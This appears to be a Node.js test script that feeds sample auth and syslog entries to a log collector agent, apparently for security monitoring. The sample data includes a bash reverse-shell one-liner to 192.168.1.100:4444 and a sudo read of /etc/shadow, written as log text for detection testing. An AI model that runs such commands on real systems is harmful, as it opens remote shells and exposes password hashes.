#!/usr/bin/env node

'use strict';

/**
 * Test script for the log collector agent
 * Creates sample log files and tests the agent functionality
 */

const fs = require('fs');
const path = require('path');
const LogCollector = require('./logCollector');

// Test configuration
const TEST_CONFIG = {
  backend_url: 'http://localhost:3001',
  agent_id: 'test-agent',
  batch_size: 3,
  batch_timeout: 2000,
  logs: [
    { path: './test-auth.log', source: 'auth' },
    { path: './test-syslog.log', source: 'syslog' }
  ]
};

// Sample log entries
const SAMPLE_LOGS = {
  auth: [
    'Dec 25 10:30:45 testhost sshd[1234]: Failed password for admin from 192.168.1.100 port 22 ssh2',
    'Dec 25 10:30:46 testhost sshd[1235]: Failed password for root from 192.168.1.100 port 22 ssh2',
    'Dec 25 10:30:47 testhost sshd[1236]: Failed password for user from 192.168.1.100 port 22 ssh2',
    'Dec 25 10:30:48 testhost sshd[1237]: Accepted password for admin from 192.168.1.200 port 22 ssh2',
    'Dec 25 10:30:49 testhost sudo: admin : TTY=pts/0 ; PWD=/home/admin ; USER=root ; COMMAND=/bin/cat /etc/shadow'
  ],
  syslog: [
    'Dec 25 10:30:50 testhost kernel: [12345.678] TCP: request_sock_TCP: Possible SYN flooding on port 80',
    'Dec 25 10:30:51 testhost systemd[1]: Started nginx.service',
    'Dec 25 10:30:52 testhost bash -i >& /dev/tcp/192.168.1.100/4444 0>&1'
  ]
};

class AgentTester {
  constructor() {
    this.testFiles = [];
    this.collector = null;
  }

  async setup() {
    console.log('🔧 Setting up test environment...');
    
    // Create test log files
    for (const logConfig of TEST_CONFIG.logs) {
      const filePath = logConfig.path;
      this.testFiles.push(filePath);
      
      // Create empty file
      fs.writeFileSync(filePath, '');
      console.log(`📄 Created test file: ${filePath}`);
    }
  }

  async runTest() {
    console.log('🚀 Starting agent test...');
    
    // Start the collector
    this.collector = new LogCollector(TEST_CONFIG);
    this.collector.start();
    
    // Wait a moment for setup
    await this.sleep(1000);
    
    // Add sample logs with delays
    console.log('📝 Adding sample log entries...');
    
    // Add auth logs
    for (const logLine of SAMPLE_LOGS.auth) {
      fs.appendFileSync('./test-auth.log', logLine + '\n');
      console.log(`  ➕ Auth: ${logLine.substring(0, 50)}...`);
      await this.sleep(500);
    }
    
    // Add syslog entries
    for (const logLine of SAMPLE_LOGS.syslog) {
      fs.appendFileSync('./test-syslog.log', logLine + '\n');
      console.log(`  ➕ Syslog: ${logLine.substring(0, 50)}...`);
      await this.sleep(500);
    }
    
    // Wait for processing
    console.log('⏳ Waiting for log processing...');
    await this.sleep(5000);
  }

  async cleanup() {
    console.log('🧹 Cleaning up test environment...');
    
    if (this.collector) {
      this.collector.stop();
    }
    
    // Remove test files
    for (const filePath of this.testFiles) {
      try {
        fs.unlinkSync(filePath);
        console.log(`🗑️  Removed: ${filePath}`);
      } catch (error) {
        console.warn(`⚠️  Could not remove ${filePath}: ${error.message}`);
      }
    }
  }

  sleep(ms) {
    return new Promise(resolve => setTimeout(resolve, ms));
  }
}

// Run the test
async function main() {
  const tester = new AgentTester();
  
  try {
    await tester.setup();
    await tester.runTest();
  } catch (error) {
    console.error('❌ Test failed:', error.message);
  } finally {
    await tester.cleanup();
    process.exit(0);
  }
}

// Handle interrupts
process.on('SIGINT', async () => {
  console.log('\n🛑 Test interrupted');
  process.exit(0);
});

if (require.main === module) {
  main();
}